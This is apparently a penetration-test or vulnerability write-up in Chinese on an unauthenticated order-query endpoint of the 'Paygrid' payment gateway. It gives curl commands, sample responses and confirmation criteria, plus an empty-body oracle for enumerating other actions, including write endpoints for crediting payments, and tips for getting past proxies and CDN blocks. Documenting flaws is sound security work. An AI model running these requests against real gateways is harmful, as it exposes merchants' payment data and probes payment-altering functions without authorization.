# Paygrid 收银台后端 POST /webH5/webH5/pay 未鉴权订单全量查询

## 0. 目标与指纹

| 项 | 值 |
|---|---|
| 收银台前端 | `https://<CASHIER_HOST>.paygrid.cloud/qr?orderMark=<ORDER_MARK>&orderNo=<ORDER_NO>` |
| 实际后端网关 | `https://gateway.paygrid.world` |
| 后端栈 | Tomcat（404 为 `<title>HTTP Status 404 – Not Found</title>`）+ JSON API |
| 响应信封 | `{"code":"0000","data":{...},"msg":"SUCCESS","signature":null}` |

`signature` 恒为 `null`：服务端既不做响应签名，也不校验请求签名——这是「缺鉴权」的强指纹。

## 1. 前置条件

1. HTTPS 可达 `gateway.paygrid.world`；**无需账号 / Cookie / Access-Token / Authorization / 签名头**。
2. 持有一对**配套**的 `orderNo`（长数字串）+ `orderMark`（短数字串）。
   - 二者由商户下单响应里的 `THIRD_URL`（收银台跳转地址）明文携带：
     `https://<CASHIER_HOST>.paygrid.cloud/qr?orderMark=<ORDER_MARK>&orderNo=<ORDER_NO>`
   - 属于典型二次泄露面：聊天记录、客服截图、浏览器历史、Referer、访问日志、订单回收站均可能留下。
3. 本机若有 TUN/fake-IP/全局代理，curl 必须加 `--noproxy '*'`；证书异常加 `-k`。

## 2. 路由定标（必做，防 catch-all 假阳性）

只有**双前缀** `/webh5/webH5/` 是真实路由：

```bash
# 正例：200
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://gateway.paygrid.world/webh5/webH5/pay' \
  -H 'Content-Type: application/json' \
  --data '{"orderNo":"<ORDER_NO>","orderMark":"<ORDER_MARK>"}'

# 阴性对照 1：单层前缀 → 404 / 431B Tomcat 错误页
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://gateway.paygrid.world/webh5/pay' \
  -H 'Content-Type: application/json' \
  --data '{"orderNo":"<ORDER_NO>","orderMark":"<ORDER_MARK>"}'

# 阴性对照 2：目录根 → 404 / 431B
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://gateway.paygrid.world/webh5/'
```

实测结论：仅 `/webh5/webH5/pay` → 200，其余 404。两个 404 是不可省的，用来证明 200 不是网关的 catch-all 回落。

## 3. 正例请求与响应（值已脱敏）

```http
POST /webh5/webH5/pay HTTP/1.1
Host: gateway.paygrid.world
Content-Type: application/json

{"orderNo":"<ORDER_NO>","orderMark":"<ORDER_MARK>"}
```

```http
HTTP/1.1 200
Content-Type: application/json

{"code":"0000",
 "data":{"merchantCode":"<MERCHANT_CODE>",
         "outTradeNo":"<PLATFORM_TRADE_NO>",
         "payAmount":500.00,
         "currencyCode":"PKR",
         "countryCode":"PAK",
         "callbackUrl":"https://<MERCHANT_CALLBACK_HOST>",
         "expireTime":300,
         "orderStatus":null,
         "orderCreateTime":"<YYYY-MM-DDTHH:MM:SSZ>",
         "paymentMethod":[{"payProductCode":"PAKEASYPAISA","payProductName":"Easypaisa"},
                          {"payProductCode":"PAKJAZZCASH","payProductName":"Jazzcash"}]},
 "msg":"SUCCESS",
 "signature":null}
```

> 实测样本：1377 字节，`payAmount=500.00`、`currencyCode=PKR`、`countryCode=PAK`，通道为 Easypaisa / Jazzcash。

## 4. 判据

成立条件（同时满足）：

1. 零 Cookie / 零 Authorization / 零签名头，HTTP **200**；
2. `code == "0000"` 且 `data.merchantCode` 非空（是真业务数据，不是错误信封）；
3. `signature == null`（无响应签名，说明该接口对外设计就是明文）；
4. 第 2 节的阴性对照为 404。

反向经验：**订单过期不影响读取**。实测订单 `orderCreateTime` 与查询时间相差 3 小时以上（远超 `expireTime=300s`），仍返回全部字段 → 历史订单号同样有效，不必赶在支付窗口内。

## 5. 字段价值（往下利用的抓手）

| 字段 | 用途 |
|---|---|
| `merchantCode` | 商户号 → 关联同商户其它站点/订单，判断归属 |
| `outTradeNo` | 平台订单号 → 对账、与商户侧单号对照 |
| `payAmount` / `currencyCode` / `countryCode` | 金额与地域画像 |
| `callbackUrl` | **商户业务系统域名** → 资产关联入口（常见为另一个站点） |
| `orderCreateTime` / `expireTime` | 订单时效判断 |
| `paymentMethod[].payProductCode` | 该商户/地区可用支付通道（PAKEASYPAISA / PAKJAZZCASH …） |

## 6. 同网关其它动作（空 body oracle）

对 `POST /webh5/webH5/<action>` 发空 body `{}`，按报错判断动作是否存在、参数校验是否先于鉴权：

| action | 空 body 回显 | 解读 |
|---|---|---|
| `getOrderStatus` | `field 'orderNo' can't be empty` | 动作存在，先校验参数 |
| `getPHLOrderStatus` | `field 'orderNo' can't be empty` | 同上（PHL = 菲律宾线） |
| `gcashTocPayQuery` | `field 'orderNo' can't be empty` | GCash 相关查询 |
| `pakCollectionTrans` | `field 'orderMark' can't be empty` | **写面**（巴基斯坦代收入账） |
| `collectionTrans` | `Phone format is incorrect` | **写面**（代收） |
| `phlCollectionTrans` | `parameter error` | **写面**（菲律宾代收） |
| `cashierIncident` | `code 0000 SUCCESS` | 收银台事件上报，空 body 即成功 |

判读规则：

- 返回**字段名报错** ⇒ 动作存在，且参数校验先于任何鉴权检查（下一步入口线索）；
- 返回 **404** ⇒ 动作名不对或未部署；
- 所有响应 `signature` 恒 `null`，全程不要求任何鉴权头。

⚠️ 三个 `*CollectionTrans*` 是**写面**（代收入账/状态变更）。本轮只取了空 body 的字段校验 oracle，**未投递任何有效写请求，也未观测到订单状态翻转**。要测写面务必：确认授权范围、用最小金额、选可回滚/幂等的请求、先备份订单状态，切勿盲投。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 404 + Tomcat 错误页 | 路径前缀写错，必须双前缀 `/webh5/webH5/` |
| 200 但 `code=9999` / 参数错 | `orderNo` 与 `orderMark` 不配套，必须来自同一订单 |
| 403 / 验证挑战页 | 前置代理或 CDN 拦截；换固定出口、`--noproxy '*'` |
| 连接超时 / TLS 错 | SNI 需钉域名，不要裸 IP；自签/中间人环境加 `-k` |
| 返回代理拦截页 | 本机 TUN/全局代理接管，加 `--noproxy '*'` 或 `trust_env=False` |

## 8. 影响与边界（如实记录）

**成立**：任何拿到（或能猜到）`orderNo` + `orderMark` 的一方，无需登录即可读取支付订单的金额、商户号、平台单号、商户回调地址与可用支付通道 —— 未授权访问 + 商户侧信息泄露。

**未验证（不要当成结论）**：
- `orderNo` 疑似以 `YYMMDD` 开头（如 `261109...`），后段随机性未知，**能否枚举邻近订单未验证**；
- 三个 `*CollectionTrans*` 写面是否存在越权入账/状态篡改，未投递有效请求；
- 是否存在跨商户读取（当前样本只有一个商户号）。